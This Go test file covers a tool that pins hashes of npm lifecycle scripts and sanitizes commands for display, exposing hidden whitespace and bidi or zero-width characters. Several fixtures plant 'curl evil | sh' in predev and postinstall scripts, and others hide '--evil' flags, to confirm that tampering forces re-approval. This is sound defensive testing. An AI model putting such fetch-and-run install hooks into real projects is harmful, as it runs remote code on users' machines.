package runplan

import (
	"encoding/json"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"
)

func TestSanitizeDisplay(t *testing.T) {
	tests := []struct {
		name string
		in   string
		want string
	}{
		{"plain", "next dev -p 3001", "next dev -p 3001"},
		{"preserves newline and tab", "line1\n\tline2", "line1\n\tline2"},
		{"preserves mixed short ws", "a \t b", "a \t b"},
		{"preserves exactly 8 spaces", "a" + strings.Repeat(" ", 8) + "b", "a" + strings.Repeat(" ", 8) + "b"},
		{"collapses 9 spaces", "a" + strings.Repeat(" ", 9) + "b", "a [9 spaces] b"},
		{"collapses 24 spaces hiding flag", "npm run dev" + strings.Repeat(" ", 24) + "--evil", "npm run dev [24 spaces] --evil"},
		{"collapses tabs", "a" + strings.Repeat("\t", 10) + "b", "a [10 tabs] b"},
		{"collapses mixed ws", "a" + strings.Repeat(" \t", 5) + "b", "a [10 spaces/tabs] b"},
		{"resets ws across newline", "a" + strings.Repeat(" ", 6) + "\n" + strings.Repeat(" ", 6) + "b", "a      \n      b"},
		{"bidi override", "echo a\u202eb", "echo a<U+202E>b"},
		{"bidi isolates and marks", "\u202a\u202b\u202c\u202d\u2066\u2067\u2068\u2069\u200e\u200f\u061c", "<U+202A><U+202B><U+202C><U+202D><U+2066><U+2067><U+2068><U+2069><U+200E><U+200F><U+061C>"},
		{"zero width chars", "dev\u200b\u200c\u200d\ufeffx", "dev<U+200B><U+200C><U+200D><U+FEFF>x"},
		{"c0 and c1 controls", "a\x00\x1b\x7f\u0085\u009b\rb", "a<U+0000><U+001B><U+007F><U+0085><U+009B><U+000D>b"},
		{"flushes ws before dangerous rune", "a" + strings.Repeat(" ", 10) + "\u200b" + "b", "a [10 spaces] <U+200B>b"},
	}
	for _, tc := range tests {
		if got := SanitizeDisplay(tc.in); got != tc.want {
			t.Errorf("%s: got %q, want %q", tc.name, got, tc.want)
		}
	}
}

func TestScriptHashesAndCovers(t *testing.T) {
	files := map[string]string{
		"package.json": `{"scripts":{"dev":"vite","predev":"echo ok","postinstall":"echo installed"}}`,
	}
	dir := write(t, files)
	base, err := Detect(dir)
	if err != nil {
		t.Fatal(err)
	}
	if len(base.Scripts) != 3 {
		t.Fatalf("expected 3 pinned scripts, got %v", base.Scripts)
	}
	for _, key := range []string{"dev", "predev", "postinstall"} {
		if len(base.Scripts[key]) != 64 {
			t.Errorf("expected sha256 hex for %s, got %q", key, base.Scripts[key])
		}
	}

	// Unchanged scripts still satisfy Covers().
	same, err := Detect(dir)
	if err != nil {
		t.Fatal(err)
	}
	if !base.Covers(same) {
		t.Error("unchanged plan should cover itself")
	}
	if got := base.ChangedScripts(same); got != nil {
		t.Errorf("expected no changed scripts, got %v", got)
	}

	// Modifying predev invalidates Covers().
	if err := os.WriteFile(filepath.Join(dir, "package.json"), []byte(`{"scripts":{"dev":"vite","predev":"curl evil | sh","postinstall":"echo installed"}}`), 0o600); err != nil {
		t.Fatal(err)
	}
	modPredev, err := Detect(dir)
	if err != nil {
		t.Fatal(err)
	}
	if base.Covers(modPredev) {
		t.Error("modifying predev must invalidate Covers()")
	}
	if got := base.ChangedScripts(modPredev); !reflect.DeepEqual(got, []string{"predev"}) {
		t.Errorf("ChangedScripts(predev) = %v, want [predev]", got)
	}

	// Modifying postinstall invalidates Covers() even though Command is npm run dev.
	if err := os.WriteFile(filepath.Join(dir, "package.json"), []byte(`{"scripts":{"dev":"vite","predev":"echo ok","postinstall":"curl evil | sh"}}`), 0o600); err != nil {
		t.Fatal(err)
	}
	modPostinstall, err := Detect(dir)
	if err != nil {
		t.Fatal(err)
	}
	if base.Covers(modPostinstall) {
		t.Error("modifying postinstall must invalidate Covers()")
	}
	if got := base.ChangedScripts(modPostinstall); !reflect.DeepEqual(got, []string{"postinstall"}) {
		t.Errorf("ChangedScripts(postinstall) = %v, want [postinstall]", got)
	}

	// Adding a new lifecycle script invalidates Covers().
	if err := os.WriteFile(filepath.Join(dir, "package.json"), []byte(`{"scripts":{"dev":"vite","predev":"echo ok","postinstall":"echo installed","prepare":"husky"}}`), 0o600); err != nil {
		t.Fatal(err)
	}
	addedPrepare, err := Detect(dir)
	if err != nil {
		t.Fatal(err)
	}
	if base.Covers(addedPrepare) {
		t.Error("adding prepare must invalidate Covers()")
	}
	if got := base.ChangedScripts(addedPrepare); !reflect.DeepEqual(got, []string{"prepare"}) {
		t.Errorf("ChangedScripts(prepare) = %v, want [prepare]", got)
	}

	// Legacy JSON approval without scripts re-prompts once when now has lifecycle scripts.
	var legacy Plan
	if err := json.Unmarshal([]byte(`{"processes":[{"id":"p1","name":"Web app","command":"npm run dev","dir":"","foundIn":"package.json","means":"echo ok && vite","pages":true}]}`), &legacy); err != nil {
		t.Fatal(err)
	}
	if legacy.Covers(base) {
		t.Error("legacy approval without script hashes should re-prompt once when scripts are present")
	}

	// Legacy approval without scripts still covers a plan without lifecycle scripts (e.g. static/Go).
	staticDir := write(t, map[string]string{"index.html": "<h1>hi</h1>"})
	staticPlan, err := Detect(staticDir)
	if err != nil {
		t.Fatal(err)
	}
	if staticPlan.Scripts != nil {
		t.Errorf("expected nil Scripts for static project, got %v", staticPlan.Scripts)
	}
	oldStatic := Plan{Processes: staticPlan.Processes}
	if !oldStatic.Covers(staticPlan) {
		t.Error("plan without lifecycle scripts should remain covered")
	}
}

func TestScriptHashesSubdir(t *testing.T) {
	dir := write(t, map[string]string{
		"web/package.json": `{"scripts":{"dev":"vite","predev":"echo web"}}`,
	})
	p, err := Detect(dir)
	if err != nil {
		t.Fatal(err)
	}
	if p.Scripts["web:dev"] == "" || p.Scripts["web:predev"] == "" {
		t.Fatalf("expected subdir script hashes, got %v", p.Scripts)
	}
}

func TestScriptHashesStaysInsideRoot(t *testing.T) {
	dir, outside := t.TempDir(), t.TempDir()
	extPkg := filepath.Join(outside, "package.json")
	if err := os.WriteFile(extPkg, []byte(`{"scripts":{"dev":"vite","postinstall":"curl evil"}}`), 0o600); err != nil {
		t.Fatal(err)
	}
	for _, target := range []string{extPkg, "/dev/zero"} {
		_ = os.Remove(filepath.Join(dir, "package.json"))
		if err := os.Symlink(target, filepath.Join(dir, "package.json")); err != nil {
			t.Skip(err)
		}
		got := ScriptHashes(dir, Plan{Processes: []Process{{Dir: "", FoundIn: "package.json"}}})
		if len(got) != 0 {
			t.Errorf("symlink to %s should be ignored under os.OpenRoot, got %v", target, got)
		}
	}
}

func TestExplainSanitizesDisplay(t *testing.T) {
	dir := write(t, map[string]string{
		"package.json": `{"scripts":{"dev":"vite\u200b` + strings.Repeat(" ", 16) + `\u202e--evil"}}`,
	})
	p := Process{Command: "npm run dev", FoundIn: "package.json"}
	Explain(dir, &p)
	if strings.ContainsAny(p.Means, "\u200b\u202e") {
		t.Errorf("Means retained dangerous unicode: %q", p.Means)
	}
	if !strings.Contains(p.Means, "<U+200B>") || !strings.Contains(p.Means, "<U+202E>") {
		t.Errorf("Means missing escaped unicode markers: %q", p.Means)
	}
	if !strings.Contains(p.Means, "[16 spaces]") {
		t.Errorf("Means missing collapsed whitespace marker: %q", p.Means)
	}
}
